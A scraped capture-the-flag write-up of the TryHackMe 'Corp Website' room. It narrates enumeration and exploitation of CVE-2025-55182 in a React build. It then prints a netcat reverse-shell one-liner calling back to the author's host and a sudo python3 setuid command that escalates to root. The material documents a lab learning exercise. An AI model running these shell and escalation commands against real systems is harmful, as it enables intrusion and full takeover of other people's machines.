# TryHackMe Write-up

- **Source URL:** https://medium.com/@osamahegazey605/tryhackme-write-up-corp-website-2026-f982155fe2f1?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260727103227/https://medium.com/@osamahegazey605/tryhackme-write-up-corp-website-2026-f982155fe2f1
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/13684 (id 13684)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# TryHackMe Write-up:Corp Website(2026)

## Introduction

My name is Osama Hegazey, and this is my first Capture The Flag (CTF) writeup. In this report, I document the process of compromising the

“Corp WebSite” machine on [TryHackMe](https://tryhackme.com/room/lafb2026e7).

The objective of this assessment was to perform enumeration, identify vulnerabilities, exploit the target, escalate privileges, and retrieve both user and root flags while documenting the methodology used throughout the engagement.

## Initial Access

The machine initially directed me to a web application running on port **3000**.

## Reconnaissance & Enumeration

Since the web application did not expose any obvious attack surface, I moved to the reconnaissance phase and performed an Nmap scan to identify additional open ports and running services.

*nmap -sV -Pn -sC 10.130.167.8*


Although the scan revealed several services, nothing immediately appeared vulnerable. I then proceeded with content discovery using tools such as **ffuf**, **Gobuster**, and **Dirsearch** to identify hidden directories and files.

In addition, I manually reviewed the page source and JavaScript files searching for potential attack vectors. During this process, the only interesting finding was the ***/\_next/static/chunks/fd5f064b2a3f9309.js*** endpoint, which appeared worth investigating further.

## Vulnerability Discovery

During manual reconnaissance, I identified that the application was using **React Package version (**19.3.0-canary-52684925–20251110**)**, which is vulnerable to **CVE-2025–55182**.

After researching the vulnerability and testing the affected functionality, I confirmed that it could be exploited to achieve **Remote Code Execution (RCE)** on the target machine.

## Exploitation

After confirming the vulnerability, I searched for a public Proof of Concept (PoC) exploit for **CVE-2025–55182**. During this process, I discovered a **Malicios Json Payload**

Using this PoC as a reference, I crafted a malicious POST request targeting the vulnerable endpoint.

To verify command execution, I executed the `id` command through the exploit. The server responded with the user `daniel`, confirming successful Remote Code Execution.

## Reverse Shell

After confirming command execution, I replaced the payload with a reverse shell command to obtain interactive access to the target system.

`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc my_ip 4444 >/tmp/f`
After sending the payload and setting up a Netcat listener on port **4444**, I successfully received a reverse shell connection from the target machine.

## User Flag

With shell access established, I began post-exploitation enumeration and navigated through the system files. During this phase, I located the `user.txt` file and successfully retrieved the user flag.

## Privilege Escalation

After obtaining the user flag, I moved on to privilege escalation in order to gain root access.

I started with standard enumeration techniques, including checking Linux capabilities using:

`getcap -r / 2>/dev/null`
and searching for SUID binaries using:

`find / -perm 4000 -type f 2>/dev/null`
However, neither revealed an immediate privilege escalation vector. I then inspected Sudo privileges using:

`sudo -l`
which revealed a potentially dangerous misconfiguration.

From the Sudo output, I identified a binary that could be executed with elevated privileges. I cross-referenced the binary with [GTFOBins](https://gtfobins.org/) and found a suitable privilege escalation technique.

Using the following payload:

`sudo /usr/bin/python3 -c 'import os; os.setuid(0); os.execl("/bin/sh", "sh")'`
I successfully escalated privileges to root. After gaining root access, I navigated to `/root` and retrieved the `root.txt` flag.

Through this challenge, I gained practical experience in reconnaissance, web exploitation, reverse shells, and Linux privilege escalation techniques.

Thanks for reading! I really appreciate your time and attention. Don’t forget to subscribe for more content and updates!
